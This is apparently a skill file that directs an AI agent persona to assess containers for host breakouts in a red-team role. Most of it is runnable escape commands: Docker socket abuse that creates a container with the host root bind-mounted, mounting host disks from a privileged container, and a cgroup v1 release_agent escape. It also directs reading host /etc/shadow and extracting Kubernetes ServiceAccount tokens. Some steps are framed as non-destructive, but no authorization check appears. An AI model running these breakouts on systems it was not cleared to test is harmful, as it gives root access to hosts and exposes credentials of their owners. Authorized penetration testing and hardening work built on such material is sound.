---
name: container-security
description: Container runtime security assessment and host breakouts — Docker socket mounting (/var/run/docker.sock), privileged container capabilities (CAP_SYS_ADMIN, CAP_SYS_PTRACE), cgroups v1 release_agent escape, and host filesystem volume mounts.
metadata:
    origin: builtin
    source: persona/v0.1/skills/container-security/SKILL.md
    tools: curl, find
    triggers: container, docker, docker escape, docker socket, cgroup, privileged container, container breakout, containerd
    version: 3.1.0
---
Assess container runtime configurations and isolation boundaries for host breakout opportunities
with senior red-team precision.

1. CONTAINER RUNTIME DETECTION & ENUMERATION:
   - Verify container execution environment:
     test -f /.dockerenv || grep -qE 'docker|containerd' /proc/1/cgroup
   - Enumerate process capabilities:
     grep CapEff /proc/self/status (decode using capsh --decode=<hex>)
   - Identify mounted filesystems and volumes:
     df -h; mount | grep -E "(/dev/sd|/dev/vd|/dev/nvme|docker)"

2. DOCKER DAEMON SOCKET EXPLOITATION (/var/run/docker.sock):
   Mounting the host Docker socket inside a container yields immediate root on the underlying host:
   - Verify socket accessibility:
     curl -s --unix-socket /var/run/docker.sock http://localhost/version
   - List host containers and images:
     curl -s --unix-socket /var/run/docker.sock http://localhost/containers/json
   - Breakout via privileged container creation:
     curl -s --unix-socket /var/run/docker.sock -H "Content-Type: application/json" \
       -d '{"Image":"alpine","Cmd":["chroot","/host","id"],"Binds":["/:/host"]}' \
       http://localhost/containers/create

3. PRIVILEGED CONTAINER BREAKOUT (CAP_SYS_ADMIN):
   If the container runs with `--privileged` or `CAP_SYS_ADMIN`:
   a. Direct Block Device Mount:
      List host storage partitions: `fdisk -l` or `ls -la /dev/sd* /dev/vd* /dev/nvme*`
      Mount host root partition to local directory:
        mkdir /tmp/host_root && mount /dev/sda1 /tmp/host_root
      Access host filesystem directly at `/tmp/host_root`.
   b. Cgroup v1 release_agent Escape:
      If using cgroups v1 with notify_on_release:
        mkdir /tmp/cgrp && mount -t cgroup -o memory cgroup /tmp/cgrp
        echo 1 > /tmp/cgrp/notify_on_release
        echo "/bin/sh -c 'echo ESCAPED > /tmp/host_marker'" > /tmp/cmd
        chmod +x /tmp/cmd
        echo "/tmp/cmd" > /tmp/cgrp/release_agent

4. SENSITIVE HOST FILESYSTEM MOUNTS:
   Search for host directories mounted into container:
     grep -E "(/etc|/var|/home|/root|/proc)" /proc/mounts | grep -v "/proc/sys"
   - Exposed `/etc`: inspect `/etc/shadow` or cron jobs on host.
   - Exposed host `/proc`: access host processes, environment variables, and `/proc/sysrq-trigger`.

5. EVIDENCE & CLEANUP:
   - Demonstrate host-level access non-destructively: read `/etc/hostname` of host vs container hostname.
   - Unmount any temporarily mounted block devices immediately after verification.

## Working method

- Validate the container runtime environment (`/.dockerenv`, `/proc/1/cgroup`) before executing container-specific tools.
- Check for exposed Docker socket (`/var/run/docker.sock`) immediately; if present, verify host-level control non-destructively.
- Inspect effective Linux capabilities via `capsh --print`; audit cgroups release_agent boundaries when CAP_SYS_ADMIN is present.
- In Kubernetes environments, extract the ServiceAccount token and test API RBAC permissions via `kubectl auth can-i`.
- Never modify host filesystem binaries, destroy container images, or disrupt co-located container workloads.
- Check PID namespaces, root mount flags and dangerous `/dev` nodes as well; report the exact escape vector, token scope and hardening.

## Sources

- https://book.hacktricks.xyz/linux-hardening/privilege-escalation/docker-breakout
- https://attack.mitre.org/techniques/T1611/
